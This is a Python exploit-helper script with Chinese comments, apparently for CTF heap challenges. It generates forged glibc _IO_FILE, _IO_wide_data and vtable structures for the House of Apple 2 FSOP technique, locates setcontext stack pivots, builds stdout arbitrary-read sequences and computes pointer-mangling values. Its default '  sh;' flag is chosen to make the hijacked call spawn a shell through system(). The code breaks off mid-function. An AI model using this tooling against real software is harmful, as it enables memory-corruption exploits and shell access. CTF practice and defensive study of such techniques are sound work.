#!/usr/bin/env python3
"""pwn-heap-fsop-iofile 辅助脚本 —— _IO_FILE/_IO_wide_data 字段偏移表 / House of Apple 2 伪造结构生成 /
_IO_2_1_stdout_ 任意读构造 / PTR_MANGLE 正反算 / setcontext 落点实测（零第三方依赖）。

子命令：
  offsets       按 --glibc 2.31/2.35/2.39/2.42 输出 _IO_FILE / _IO_wide_data / _IO_jump_t 关键偏移，
                每个字段带"来源"标注；给 --libc 时直接解析该 ELF 的 .dynsym 出符号真实偏移，
                并从 libc 里的版本串自动判定 glibc 版本
  setcontext-scan  在给定 libc 上逐字节 decode setcontext 的寄存器加载序列：pivot 偏移、基址寄存器
                （rdi 还是 rdx）、ucontext 各寄存器槽位；这一步决定能不能把 __doallocate 指到 setcontext+N
  apple2        House of Apple 2 伪造结构生成：_IO_FILE_plus / _IO_wide_data / _wide_vtable 三层，
                输出逐 qword 的偏移→值→含义表；给 --rip/--rsp/... 时同时把伪造 FILE 当 ucontext 用
  stdout-leak   _IO_2_1_stdout_ 任意读：0xfbad1800 + write_base/write_ptr 的 qword 序列与还原序列
  ptr-mangle    PTR_MANGLE / PTR_DEMANGLE（64 位 rol 17、32 位 rol 9）
  selftest      内置断言（不读外部文件）

示例：
  python3 helper.py offsets --glibc 2.35 --json
  python3 helper.py offsets --glibc 2.42 --libc ./libc.so.6 --json
  python3 helper.py setcontext-scan --libc ./libc.so.6 --json
  python3 helper.py apple2 --fake-file 0x5555555592a0 --fake-wide 0x5555555593a0 --fake-vtable 0x5555555594a0 --target 0x7ffff7d54790 --libc ./libc.so.6
  python3 helper.py stdout-leak --target 0x7ffff7e00000 --len 0x40 --stdout 0x7ffff7f085c0 --json
  python3 helper.py ptr-mangle --value 0x7ffff7fc4be0 --guard 0x1234567890 --mode mangle
"""
from __future__ import annotations

import argparse
import json
import os
import re
import struct
import sys

# ------------------------------------------------------------------ _IO_FILE / _IO_wide_data 布局

# _IO_FILE 布局自 2.27 起在 x86-64 上没有挪动过；这里每个字段都标来源，
# 表里出现"ptype 复核"的格子说明它跟 ABI 细节绑定，换 libc 必须先 ptype /o。
FILE_FIELDS = [
    ("_flags",          0x00, "int",     "实测稳定（2.31/2.35/2.42 同）"),
    ("_IO_read_ptr",    0x08, "char*",   "实测稳定"),
    ("_IO_read_end",    0x10, "char*",   "实测稳定"),
    ("_IO_read_base",   0x18, "char*",   "实测稳定"),
    ("_IO_write_base",  0x20, "char*",   "实测稳定"),
    ("_IO_write_ptr",   0x28, "char*",   "实测稳定"),
    ("_IO_write_end",   0x30, "char*",   "实测稳定"),
    ("_IO_buf_base",    0x38, "char*",   "实测稳定"),
    ("_IO_buf_end",     0x40, "char*",   "实测稳定"),
    ("_IO_save_base",   0x48, "char*",   "实测稳定"),
    ("_IO_backup_base", 0x50, "char*",   "实测稳定"),
    ("_IO_save_end",    0x58, "char*",   "实测稳定"),
    ("_markers",        0x60, "void*",   "实测稳定"),
    ("_chain",          0x68, "FILE*",   "实测稳定；2.35+ 被 _IO_flush_all_lockp 遍历，必须可解引用"),
    ("_fileno",         0x70, "int",     "实测稳定"),
    ("_flags2",         0x74, "int",     "实测稳定"),
    ("_old_offset",     0x78, "off_t",   "实测稳定（2.31+ 为 _old_offset）"),
    ("_cur_column",     0x80, "ushort",  "实测稳定"),
    ("_vtable_offset",  0x82, "schar",   "实测稳定"),
    ("_shortbuf",       0x83, "char[1]", "实测稳定"),
    ("_lock",           0x88, "lock*",   "实测稳定"),
    ("_offset",         0x90, "off64_t", "实测稳定"),
    ("_codecvt",        0x98, "void*",   "实测稳定"),
    ("_wide_data",      0xa0, "wide*",   "实测稳定；House of Apple 2 的入口"),
    ("_freeres_list",   0xa8, "FILE*",   "实测稳定"),
    ("_freeres_buf",    0xb0, "void*",   "实测稳定"),
    ("__pad5",          0xb8, "size_t",  "实测稳定"),
    ("_mode",           0xc0, "int",     "实测稳定；>0 走 wide 分支（_IO_flush_all_lockp）"),
    ("_unused2",        0xc8, "char[15]","实测稳定"),
    ("vtable",          0xd8, "jump_t*", "实测稳定；_IO_FILE_plus 的最后一格"),
]

WIDE_FIELDS = [
    ("_IO_read_ptr",    0x00, "wchar*",  "实测稳定"),
    ("_IO_read_end",    0x08, "wchar*",  "实测稳定"),
    ("_IO_read_base",   0x10, "wchar*",  "实测稳定"),
    ("_IO_write_base",  0x18, "wchar*",  "实测稳定；House of Apple 2 要求 = 0"),
    ("_IO_write_ptr",   0x20, "wchar*",  "实测稳定；wide 分支的判据一侧"),
    ("_IO_write_end",   0x28, "wchar*",  "实测稳定"),
    ("_IO_buf_base",    0x30, "wchar*",  "实测稳定；_IO_wdoallocbuf 首判 `[wide+0x30] == 0`"),
    ("_IO_buf_end",     0x38, "wchar*",  "实测稳定"),
    ("_IO_save_base",   0x40, "wchar*",  "实测稳定"),
    ("_IO_backup_base", 0x48, "wchar*",  "实测稳定"),
    ("_IO_save_end",    0x50, "wchar*",  "实测稳定"),
    ("_IO_state",       0x58, "mbstate", "ptype 复核"),
    ("_IO_last_state",  0x60, "mbstate", "ptype 复核"),
    ("_codecvt",        0x68, "codecvt*","ptype 复核（_IO_codecvt 内部随版本变）"),
    ("_shortbuf",       0xd8, "wchar[1]","ptype 复核"),
    ("_wide_vtable",    0xe0, "jump_t*", "实测稳定；House of Apple 2 的落点"),
]

# _IO_jump_t 槽位：只列实测精确命中符号的格子，其余标 ptype。
# 2.42 实证：_IO_file_jumps+0x18 == _IO_file_overflow、+0x68 == _IO_file_doallocate、
# _IO_wfile_jumps+0x18 == _IO_wfile_overflow，且 _IO_wdoallocbuf 里是 `call qword [rax+0x68]`。
JUMP_FIELDS = [
    ("__dummy",      0x00, "2.42 实测为 0"),
    ("__dummy2",     0x08, "2.42 实测为 0"),
    ("__finish",     0x10, "2.42 实测：_IO_file_jumps+0x10 == _IO_file_finish"),
    ("__overflow",   0x18, "2.42 实测：_IO_file_overflow / _IO_wfile_overflow 精确命中"),
    ("__uflow",      0x20, "2.42 实测：_IO_file_underflow / _IO_wfile_underflow"),
    ("__pbackfail",  0x28, "ptype 复核"),
    ("__xsputn",     0x38, "2.42 实测：_IO_file_xsputn 精确命中（-0x20 变体打的就是这一格）"),
    ("__xsgetn",     0x40, "ptype 复核"),
    ("__seekoff",    0x48, "2.42 实测：_IO_file_seekoff"),
    ("__seekpos",    0x50, "ptype 复核"),
    ("__setbuf",     0x58, "2.42 实测：_IO_file_setbuf"),
    ("__sync",       0x60, "2.42 实测：_IO_file_sync"),
    ("__doallocate", 0x68, "2.42 实测：_IO_file_doallocate + `call [rax+0x68]`（常被误写成 0x60）"),
    ("__read",       0x70, "2.42 实测：_IO_file_read"),
    ("__write",      0x78, "2.42 实测：_IO_file_write"),
    ("__seek",       0x80, "2.42 实测：_IO_file_seek"),
    ("__close",      0x88, "2.42 实测：_IO_file_close"),
    ("__stat",       0x90, "2.42 实测：_IO_file_stat"),
    ("__showmanyc",  0x98, "ptype 复核"),
]

SIZES = [
    ("_IO_FILE",       0xE0, "sizeof(struct _IO_FILE) == 0xd8，含 vtable 的 _IO_FILE_plus 为 0xe0"),
    ("_IO_FILE_plus",  0xE0, "实测稳定（vtable 在 0xd8）"),
    ("_IO_strfile",    0xF0, "_IO_FILE_plus + _s{_allocate_buffer@0xe0, _free_buffer@0xe8}；ptype 复核"),
    ("_IO_wide_data",  0xE8, "到 _wide_vtable 结束（0xe0 + 8）；ptype 复核"),
]

# 符号清单：给 --libc 才有真实偏移，否则一律 unknown（禁止编数）
SYMBOLS = [
    ("_IO_2_1_stdin_",         "stdout 家族的邻居，_IO_list_all 遍历的起点之一"),
    ("_IO_2_1_stdout_",        "任意读：改 write_base/write_ptr 后下一次 flush 直接吐内存"),
    ("_IO_2_1_stderr_",        "House of Kiwi 的落点（__malloc_assert 走 stderr）"),
    ("_IO_list_all",           "FSOP 的链表头；2.35+ 是 _IO_FILE_plus *，_chain 必须能解引用"),
    ("_IO_wfile_jumps",        "House of Apple 2 的 vtable 基址（-0x20 / 0 见 apple2）"),
    ("_IO_file_jumps",         "House of Kiwi 依赖它保持有效（stderr 的 vtable）"),
    ("_IO_str_jumps",          "House of Orange 路线；2.34+ 的 _IO_str_overflow 加了 vtable 距离校验"),
    ("_IO_wstrn_jumps",        "wide 版 str 流跳跃表（备用落点）"),
    ("__free_hook",            "2.34 起只剩兼容符号：能被 readelf 看到，但 _int_free 不再读它"),
    ("__malloc_hook",          "同上：符号在、语义没了"),
    ("setcontext",             "ORW 主力；pivot 偏移用 setcontext-scan 在目标 libc 上量"),
    ("system",                 "__doallocate 最省事的落点（rdi = fake FILE，故 _flags 放 \"  sh;\"）"),
    ("_IO_wfile_overflow",     "House of Apple 2 的入口函数；断点就打它"),
    ("_IO_wdoallocbuf",        "内部 `call [wide_vtable+0x68]` 的实现处"),
    ("_IO_str_overflow",       "2.34+ 校验 (vtable - _IO_str_jumps) 后仍需 _IO_str_jumps 基址"),
    ("_IO_wdefault_doallocate","wide 默认 doallocate，可作对照"),
    ("environ",                "栈地址泄露，配合 setcontext 定位 ROP 空间"),
    ("main_arena",             "非导出符号：通常只能从 libc-database 或 gdb `p &main_arena` 取"),
    ("__exit_funcs",           "非导出符号：__run_exit_handlers 的链表头，2.34+ 需 PTR_MANGLE"),
]

# ucontext 寄存器槽位：2.42 上由 setcontext 的 mov 位移逐条 decode 得到（见 setcontext-scan）
UC_SLOTS = {
    "r8":  0x28, "r9": 0x30, "r12": 0x48, "r13": 0x50, "r14": 0x58, "r15": 0x60,
    "rdi": 0x68, "rsi": 0x70, "rbp": 0x78, "rbx": 0x80, "rdx": 0x88,
    "rax": 0x90, "rcx": 0x98, "rsp": 0xA0, "rip": 0xA8,
}
UC_NOTE = {
    "rax": "2.42 实测 setcontext 结尾有 `xor eax,eax` → rax 槽位失效；要控 rax 得另找 gadget",
    "rsp": "setcontext 在此处 `mov rsp,[base+0xa0]`；与 _IO_FILE._wide_data 同偏移 → 伪造 FILE 即伪造栈",
    "rip": "紧随其后 `push [base+0xa8]; ...; ret` → 选 ret 类 gadget，栈已在 rsp",
    "rdi": "与 _IO_FILE._chain 同偏移：OVERFLOW 内就被劫持时 _chain 无意义；要 rdi=fp 就写 fp 自身",
    "rsi": "与 _IO_FILE._fileno/_flags2 同偏移（4+4 两格）",
}

GLIBC_NOTES = {
    "2.31": [
        "__free_hook/__malloc_hook 仍被 _int_free/_int_malloc 调用 → 最短路径是 hook",
        "_IO_str_jumps/_IO_str_overflow 无 vtable 距离校验 → House of Orange 可用",
        "_IO_wfile_jumps + _wide_data 的 House of Apple 2 同样可用（作为无 hook 时的备份）",
        "_IO_list_all 是 _IO_FILE_plus *；沿 _chain 遍历",
    ],
    "2.35": [
        "hooks 只剩符号，语义已移除：readelf 能看到 __free_hook，写它没有任何效果",
        "FSOP 三件套：伪造 _IO_FILE_plus + _IO_wide_data + _wide_vtable，vtable 取 _IO_wfile_jumps(±shift)",
        "House of Apple 2 落点 = _IO_wfile_overflow → _IO_wdoallocbuf → *(wide_vtable+0x68)",
        "House of Kiwi 依赖 __malloc_assert + stderr，_IO_file_jumps 必须保持有效",
        "_IO_str_overflow 增加 (vtable - _IO_str_jumps) 距离校验 → 伪造 vtable 指进堆会被拒",
    ],
    "2.39": [
        "_IO_wfile_overflow/_wide_data 内部步进有改动 → 先在目标 libc `b _IO_wfile_overflow` 复核落点",
        "_exit_funcs 的值经 PTR_MANGLE，guard 来自 TLS fs:0x30（不是 libc 导出符号）",
        "House of Apple 2 之外可退化到 House of Cat / setcontext ORW",
    ],
    "2.42": [
        "__free_hook/__malloc_hook 符号仍在（2.42 实测 0x1ee1c8/0x1ee1c0）但无调用点",
        "setcontext 的 pivot 基址寄存器实测是 rdx（前面 `pop rdx`），不是 rdi → 必须 setcontext-scan 复核",
        "_IO_wfile_jumps 与 _IO_file_jumps 的 __doallocate 槽实测在 0x68",
        "Deiban GLIBC 2.42-13 上 _IO_2_1_stdout_/_IO_list_all/_IO_wfile_jumps 均仍在 .dynsym → 可直接取",
    ],
}


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转退出码 2（不支持 → 3），不打 traceback。"""


def hx(v) -> str:
    if isinstance(v, int):
        return "-0x%x" % (-v) if v < 0 else "0x%x" % v
    return str(v)


def parse_int(text, field="值") -> int:
    if text is None:
        raise HelperError("%s 缺失" % field)
    if isinstance(text, int):
        return text
    s = str(text).strip().replace("_", "")
    if not s:
        raise HelperError("%s 是空串" % field)
    try:
        return int(s, 0)
    except ValueError:
        raise HelperError("%s 不是合法整数: %r（支持 0x 前缀）" % (field, text))


def load_binary(path: str) -> bytes:
    try:
        with open(path, "rb") as fh:
            blob = fh.read()
    except FileNotFoundError:
        raise HelperError("文件不存在: %s" % path)
    except IsADirectoryError:
        raise HelperError("这是目录不是文件: %s" % path)
    except PermissionError:
        raise HelperError("没有读权限: %s" % path)
    except OSError as exc:
        raise HelperError("读取失败: %s (%s)" % (path, exc))
    if not blob:
        raise HelperError("文件为空: %s" % path)
    return blob


# ------------------------------------------------------------------ ELF 解析（节表 + 符号表 + 版本串）

class Elf:
    """只读 ELF：节表、.dynsym/.symtab 符号、vaddr→文件偏移、libc 版本串。"""

    def __init__(self, blob: bytes, path: str):
        self.blob = blob
        self.path = path
        if len(blob) < 0x40 or blob[:4] != b"\x7fELF":
            raise HelperError("不是 ELF（魔数不对）: %s" % path)
        self.bits = 64 if blob[4] == 2 else 32
        self.endian = "<" if blob[5] != 2 else ">"
        self.sections = []
        self.symbols = {}
        self._sections()
        self._symbols()
        m = re.search(rb"GNU C Library \(([^)]*)\)[^\\x00]*release version (\d+\.\d+)", blob, re.S)
        self.libc_version = None
        self.libc_full = None
        if m:
            self.libc_full = m.group(0).decode("utf-8", "replace")
            self.libc_version = m.group(2).decode()

    def _u(self, fmt, off):
        return struct.unpack_from(self.endian + fmt, self.blob, off)[0]

    def _sections(self):
        e_shoff = self._u("Q", 0x28) if self.bits == 64 else self._u("I", 0x20)
        e_shentsize = self._u("H", 0x3A) if self.bits == 64 else self._u("H", 0x2E)
        e_shnum = self._u("H", 0x3C) if self.bits == 64 else self._u("H", 0x30)
        e_shstrndx = self._u("H", 0x3E) if self.bits == 64 else self._u("H", 0x32)
        if not e_shoff or not e_shnum:
            raise HelperError("节表缺失（sstrip 过的 libc？）: %s" % self.path)
        raw = []
        for i in range(e_shnum):
            o = e_shoff + i * e_shentsize
            if self.bits == 64:
                name, typ, flags, addr, off, size, link, info, align, entsize = \
                    struct.unpack_from(self.endian + "IIQQQQIIQQ", self.blob, o)
            else:
                name, typ, flags, addr, off, size, link, info, align, entsize = \
                    struct.unpack_from(self.endian + "IIIIIIIIII", self.blob, o)
            raw.append({"name_off": name, "type": typ, "flags": flags, "addr": addr,
                        "off": off, "size": size, "link": link, "entsize": entsize})
        if e_shstrndx >= len(raw):
            raise HelperError("e_shstrndx 越界: %s" % self.path)
        self.strtab_off = raw[e_shstrndx]["off"]
        for s in raw:
            s["name"] = self._cstr(self.strtab_off + s["name_off"])
        self.sections = raw

    def _cstr(self, off) -> str:
        end = self.blob.find(b"\x00", off)
        if end < 0:
            return ""
        return self.blob[off:end].decode("utf-8", "replace")

    def _symbols(self):
        for sec in self.sections:
            if sec["name"] not in (".dynsym", ".symtab"):
                continue
            if sec["link"] >= len(self.sections):
                continue
            str_off = self.sections[sec["link"]]["off"]
            entsize = sec["entsize"] or (24 if self.bits == 64 else 16)
            if not entsize:
                continue
            count = sec["size"] // entsize
            for i in range(count):
                o = sec["off"] + i * entsize
                try:
                    if self.bits == 64:
                        nm, info, other, shndx, val, size = struct.unpack_from(
                            self.endian + "IBBHQQ", self.blob, o)
                    else:
                        nm, val, size, info, other, shndx = struct.unpack_from(
                            self.endian + "IIIBBH", self.blob, o)
                except struct.error:
                    break
                if not nm:
                    continue
                name = self._cstr(str_off + nm)
                if name and name not in self.symbols:
                    self.symbols[name] = {"value": val, "size": size,
                                          "section": sec["name"]}

    def vaddr_to_off(self, addr):
        for s in self.sections:
            if s["type"] == 8:  # SHT_NOBITS
                continue
            if s["addr"] <= addr < s["addr"] + s["size"]:
                return s["off"] + (addr - s["addr"])
        return None

    def sym(self, name):
        return self.symbols.get(name)


# ------------------------------------------------------------------ offsets

def resolve_glibc(glibc, elf):
    if elf is not None and elf.libc_version:
        return elf.libc_version
    if glibc:
        m = re.match(r"^(\d+\.\d+)", str(glibc).strip())
        if not m:
            raise HelperError("--glibc 要写成 2.31/2.35/2.39/2.42，收到 %r" % glibc)
        return m.group(1)
    return "2.35"


def offsets(glibc=None, libc=None, bits=64) -> dict:
    elf = None
    if libc:
        elf = Elf(load_binary(libc), libc)
    ver = resolve_glibc(glibc, elf)
    src_file = "实测稳定（2.31/2.35/2.39/2.42 同）；换 libc 用 `ptype /o struct _IO_FILE` 复核"
    fields = [{"name": n, "offset": hx(o), "type": t,
               "source": (src_file if s.startswith("实测稳定") else "需在目标 libc 上 ptype 复核"),
               "raw_source": s, "verify": "ptype /o struct _IO_FILE"}
              for (n, o, t, s) in FILE_FIELDS]
    wide = [{"name": n, "offset": hx(o), "type": t,
             "source": ("实测稳定" if s.startswith("实测稳定") else "需在目标 libc 上 ptype 复核"),
             "raw_source": s, "verify": "ptype /o struct _IO_wide_data"}
            for (n, o, t, s) in WIDE_FIELDS]
    jumps = [{"name": n, "offset": hx(o), "source": s, "verify": "ptype /o struct _IO_jump_t"}
             for (n, o, s) in JUMP_FIELDS]
    sizes = [{"name": n, "size": hx(v), "note": note} for (n, v, note) in SIZES]

    syms = []
    unknown = []
    for (name, note) in SYMBOLS:
        entry = {"name": name, "note": note, "offset": None, "source": None}
        if elf is not None:
            s = elf.sym(name)
            if s is not None:
                entry["offset"] = hx(s["value"])
                entry["source"] = "elf.%s of %s" % (s["section"], os.path.basename(elf.path))
                entry["size"] = hx(s["size"])
            else:
                entry["source"] = "未在 .dynsym/.symtab 中导出"
                unknown.append({"name": name,
                                "why": "非导出符号（局部符号被 strip）",
                                "how": "gdb 里 `p &%s` 或 libc-database 查该版本" % name})
        else:
            entry["source"] = "未给 --libc：地址 unknown"
        syms.append(entry)

    notes = list(GLIBC_NOTES.get(ver, ["未收录该版本号：按键位与实测自行复核"]))
    if elf is not None:
        notes.insert(0, "libc 实测版本串: %s" % (elf.libc_full or "未命中"))
        if ver >= "2.34":
            fh = elf.sym("__free_hook")
            if fh is not None:
                notes.append("该 libc 仍导出 __free_hook@%s —— 只是兼容符号，_int_free 已不读；"
                             "别把\"readelf 看得到\"当成\"能用\"" % hx(fh["value"]))
    verify = [
        "ptype /o struct _IO_FILE        # 字段偏移一次性核对",
        "ptype /o struct _IO_wide_data   # _wide_vtable 是否仍在 0xe0",
        "p &_IO_2_1_stdout_              # 符号偏移复核",
        "x/4i _IO_wdoallocbuf+0x10       # 确认 `call qword [rax+0x68]` 的槽位",
        "b _IO_wfile_overflow            # 触发点落点实测（Apple 2 必做）",
    ]
    return {"glibc": ver, "libc": libc, "libc_version_detected":
            (elf.libc_version if elf else None),
            "bits": bits,
            "file_fields": fields, "wide_fields": wide, "jump_fields": jumps, "sizes": sizes,
            "symbols": syms, "symbols_unknown": unknown, "version_notes": notes,
            "verify": verify,
            "rc": 0}


# ------------------------------------------------------------------ setcontext 落点实测

REG_NAME = ["rax", "rcx", "rdx", "rbx", "rsp", "rbp", "rsi", "rdi"]


def setcontext_scan(libc=None, glibc=None, limit=0x200) -> dict:
    if not libc:
        raise HelperError("setcontext-scan 需要 --libc（必须拿真 libc 量，别抄别处的 +61）")
    elf = Elf(load_binary(libc), libc)
    sc = elf.sym("setcontext")
    if sc is None:
        raise HelperError("该 ELF 没有 setcontext 符号（静态 libc 或 strip 过头）: %s" % libc)
    base = sc["value"]
    foff = elf.vaddr_to_off(base)
    if foff is None:
        raise HelperError("setcontext 落在不可读节里，无法 decode: %s" % libc)
    blob = elf.blob
    loads = []
    pivot = None
    i = 0
    while i < limit:
        fore = blob[foff + i:foff + i + 3]
        if len(fore) < 3:
            break
        rex = fore[0]
        if rex in (0x48, 0x4C) and fore[1] == 0x8B:
            modrm = fore[2]
            mod = modrm >> 6
            reg = (modrm >> 3) & 7
            rm = modrm & 7
            # [rdx+disp] / [rdi+disp]：disp8 与 disp32 两种编码都要认，
            # 2.42 的 rdi/rsi/rbp 槽就是 `48 8b 7a 68` 这类 4 字节编码
            if rm in (2, 7) and mod in (0, 1, 2):
                if mod == 2:
                    disp = struct.unpack_from("<i", blob, foff + i + 3)[0]
                    ilen = 7
                elif mod == 1:
                    disp = struct.unpack_from("<b", blob, foff + i + 3)[0]
                    ilen = 4
                else:
                    disp = 0
                    ilen = 3
                if -0x400 <= disp <= 0x400:
                    dst = REG_NAME[reg] if rex == 0x48 else "r%d" % (8 + reg)
                    bname = "rdx" if rm == 2 else "rdi"
                    loads.append({"insn_off": hx(i), "off": i, "vaddr": hx(base + i),
                                  "dst": dst, "base": bname, "disp": hx(disp),
                                  "disp_int": disp, "enc": "disp%d" % (8 * mod)})
                    if dst == "rsp" and disp == 0xA0 and pivot is None:
                        pivot = loads[-1]
                    i += ilen
                    continue
        i += 1
    if pivot is None:
        return {"libc": libc, "setcontext": hx(base), "pivot": None,
                "verdict": "没在 setcontext 前 %s 字节找到 `mov rsp,[base+0xa0]`" % hx(limit),
                "next": "把 --limit 调大；或该版本改用别的 pivot（如 `mov rsp,[rdi+0x?]` 形态）",
                "rc": 3}
    # pop rdx 在 pivot 之前 → 基址寄存器是 rdx；否则是 rdi
    popped = blob[foff:foff + pivot["off"]].find(b"\x5a") >= 0
    base_reg = "rdx" if pivot["base"] == "rdx" else "rdi"
    slots = {}
    for l in loads:
        if l["base"] != pivot["base"]:
            continue
        for name, off in UC_SLOTS.items():
            if l["disp_int"] == off:
                slots[name] = {"insn_off": l["insn_off"], "dst": l["dst"]}
    tail = blob[foff + pivot["off"]:foff + pivot["off"] + 0x80]
    rax_clobber = (b"\x31\xc0" in tail[:0x60])
    push_ret = (b"\x51" in tail and b"\xc3" in tail)
    entry_mode = ("rdi 直接指向 ucontext：`__doallocate = setcontext+%s` 就能用（rdi 来自调用约定）"
                  % hx(pivot["off"]))
    if base_reg == "rdx":
        entry_mode = ("基址是 rdx：`__doallocate(fp)` 只保证 rdi=fp，rdx 是垃圾；"
                      "要么跳 setcontext 入口（内部 `pop rdx` 拿回入参），"
                      "要么先找 `mov rdx,rdi` 类 gadget 再进 +%s" % hx(pivot["off"]))
    notes = [entry_mode,
             "pivot 前面%s `pop rdx`：说明 ucontext 指针来自入参副本" % ("有" if popped else "没有"),
             "pivot 之后%s `push rcx` + `ret`：rip 槽会在 ret 时生效" % ("有" if push_ret else "没有")]
    if rax_clobber:
        notes.append("结尾有 `xor eax,eax`：rax 槽位被清零，别指望它")
    return {"libc": libc, "libc_version": elf.libc_version, "setcontext": hx(base),
            "pivot": {"offset": hx(pivot["off"]), "vaddr": hx(base + pivot["off"]),
                      "insn": "mov rsp, [%s+0xa0]" % pivot["base"],
                      "base_reg": base_reg, "source": "byte scan of %s" % os.path.basename(libc)},
            "loads": loads, "uc_slots_hit": slots, "rax_clobbered": rax_clobber,
            "notes": notes, "verify": "gdb -q %s -ex 'x/24i setcontext'" % libc, "rc": 0}


# ------------------------------------------------------------------ House of Apple 2

APPLE_PRE = [
    "_flags 的低字节必须清掉 0x8（_IO_NO_WRITES）：否则 _IO_wfile_overflow 一进门就返回 EOF",
    "_flags 的 0x800（_IO_CURRENTLY_PUTTING）保持清零，才会走到 doallocate 分支",
    "_wide_data->_IO_write_base 必须为 0，才会进 `_IO_wdoallocbuf`",
    "_wide_data->_IO_buf_base 必须为 0（_IO_wdoallocbuf 首判就是 `[wide+0x30] == 0`）",
    "_wide_data->_wide_vtable 指向自己的伪造表，表里 +0x68 才是被 `call` 的那一格",
    "文件 vtable 必须落在 __libc_IO_vtables 段内（IO_validate_vtable），所以用 _IO_wfile_jumps±shift，不能指堆",
]


def apple2(fake_file=None, fake_wide=None, fake_vtable=None, target=None, setcontext=None,
           wfile_jumps=None, vtable_slot="0x18", flags=None, flags_str=None,
           wide_mode=False, regs=None, libc=None) -> dict:
    ff = parse_int(fake_file, "--fake-file")
    fw = parse_int(fake_wide, "--fake-wide")
    fv = parse_int(fake_vtable, "--fake-vtable")
    hit = parse_int(target, "--target") if target is not None else None
    sc = parse_int(setcontext, "--setcontext") if setcontext is not None else None
    wj = parse_int(wfile_jumps, "--wfile-jumps") if wfile_jumps is not None else None
    slot = parse_int(vtable_slot, "--vtable-slot")
    elf = Elf(load_binary(libc), libc) if libc else None
    wj_from_libc = False
    if wj is None and elf is not None:
        s = elf.sym("_IO_wfile_jumps")
        if s is not None:
            wj = s["value"]
            wj_from_libc = True
    if hit is None:
        hit = sc
    if hit is None:
        raise HelperError("要给 --target（system/setcontext 之类）或 --setcontext")

    # vtable 位移：让触发路径读到的那一格正好落在 _IO_wfile_jumps + 0x18（_IO_wfile_overflow）
    wfile_off = 0x18
    shift = wfile_off - slot
    if wj is not None:
        vtable_val = wj + shift
        vtable_src = "_IO_wfile_jumps(%s) %+d" % (hx(wj), shift)
        if wj_from_libc:
            # 从 libc 解析出来的只是文件内偏移，运行时要叠基址 —— 写成公式，别当成绝对地址
            vtable_repr = ("libc_base + %s" % hx(vtable_val) if vtable_val >= 0
                           else "libc_base - %s" % hx(-vtable_val))
            vtable_src += "；该值来自 libc 偏移，运行时需叠 libc_base"
        else:
            vtable_repr = hx(vtable_val)
    else:
        # 没 libc 时用占位：保留公式，值标 unknown
        vtable_val = shift
        vtable_repr = "_IO_wfile_jumps(unknown) %+d → 给 --libc 或 --wfile-jumps 得真值" % shift
        vtable_src = vtable_repr

    if flags is not None:
        flags_val = parse_int(flags, "--flags")
        flags_repr = hx(flags_val)
    elif flags_str is not None:
        raw = flags_str.encode("latin-1", "replace")[:8]
        flags_val = int.from_bytes(raw.ljust(8, b"\x00"), "little")
        flags_repr = "%r → %s" % (flags_str, hx(flags_val))
    else:
        flags_val = int.from_bytes(b"  sh;\x00\x00\x00", "little")  # "  sh;"：低字节 0x20，0x8 位为 0
        flags_repr = "%r → %s" % ("  sh;", hx(flags_val))

    writes = []

    def w(addr_base, off, field, value, note, group):
        writes.append({"group": group, "offset": hx(off),
                       "addr": hx(addr_base + off) if addr_base is not None else None,
                       "field": field, "value": hx(value) if isinstance(value, int) else str(value),
                       "note": note})

    # --- 第一层：_IO_FILE_plus
    w(ff, 0x00, "_flags", flags_val,
      "低字节清 0x8（_IO_NO_WRITES）；若填 \"  sh;\" 则这块地址本身就是 system 的参数", "file")
    w(ff, 0x20, "_IO_write_base", 0, "文件级 write_base；_mode<=0 时 flush 判据用 write_ptr > write_base", "file")
    w(ff, 0x28, "_IO_write_ptr", 0x1, "文件级 write_ptr = 1，让 _IO_flush_all_lockp 认定'有未刷数据'", "file")
    w(ff, 0x30, "_IO_write_end", 0x1, ">= write_ptr，避免 _IO_do_write 的区间校验先炸", "file")
    w(ff, 0x38, "_IO_buf_base", 0, "文件级 buf_base 清 0", "file")
    w(ff, 0x40, "_IO_buf_end", 0, "文件级 buf_end 清 0", "file")
    w(ff, 0x68, "_chain", 0, "2.35+ 遍历用；OVERFLOW 内就劫持成功则无所谓，返回才会读到它", "file")
    w(ff, 0x70, "_fileno", 0, "非 0/1/2 都行；_IO_wfile_overflow 不查 fd", "file")
    w(ff, 0xC0, "_mode", 0x1 if wide_mode else 0x0,
      "wide 分支开关：=1 时 flush 走 (_mode>0 && wide->write_ptr>wide->write_base)" if wide_mode
      else "=0 走文件级判据（1 > 0），要求 _IO_write_ptr=1", "file")
    w(ff, 0xD8, "vtable", vtable_repr,
      "必须是 __libc_IO_vtables 段内地址；shift 让 +%s 槽落到 _IO_wfile_overflow(%s)"
      % (hx(slot), vtable_src), "file")
    w(ff, 0xA0, "_wide_data", fw, "指向伪造的 _IO_wide_data", "file")

    # --- 第二层：_IO_wide_data
    w(fw, 0x18, "_IO_write_base", 0, "= 0 才会进 _IO_wdoallocbuf 分支", "wide")
    w(fw, 0x20, "_IO_write_ptr", 0x1, "wide 分支判据另一侧（wide_mode 时才真正被读）", "wide")
    w(fw, 0x28, "_IO_write_end", 0x1, ">= write_ptr", "wide")
    w(fw, 0x30, "_IO_buf_base", 0, "_IO_wdoallocbuf 首判：为 0 才继续往下走", "wide")
    w(fw, 0x38, "_IO_buf_end", 0, "保持 0，避免被当成真实缓冲长度", "wide")
    w(fw, 0xE0, "_wide_vtable", fv, "→ 伪造 jump 表；这一层 _IO_wdoallocbuf 不做段校验", "wide")

    # --- 第三层：伪造 _wide_vtable
    w(fv, 0x68, "__doallocate", hit,
      "`call qword [rax+0x68]` 的落点，rdi = fake_file（不是 wide、不是 vtable）", "vtable")

    # --- 可选：把 fake_file 当 ucontext 用（__doallocate = setcontext+pivot）
    uc_used = False
    if sc is not None:
        uc_used = True
        for name in ("rip", "rsp", "rdi", "rsi", "rdx", "rbx", "rbp",
                     "r8", "r9", "r12", "r13", "r14", "r15", "rax", "rcx"):
            if regs and regs.get(name) is not None:
                w(ff, UC_SLOTS[name], "uc.%s" % name, parse_int(regs[name], "--%s" % name),
                  UC_NOTE.get(name, "ucontext 槽位（2.42 实测偏移 %s）" % hx(UC_SLOTS[name])),
                  "ucontext")
        # setcontext 入口路径的两个硬前置
        w(ff, 0xE0, "uc.fnstcw 目标", fv,
          "setcontext 会 `fnstcw [base+0xe0]`（2 字节写）：这个 qword 必须是可写指针；"
          "正好与 _wide_data/_wide_vtable 区重叠时只能指向堆内可写地址", "ucontext")

    collisions = []
    for name, off in UC_SLOTS.items():
        hit_field = [f for (f, o, _t, _s) in FILE_FIELDS if o == off]
        if hit_field:
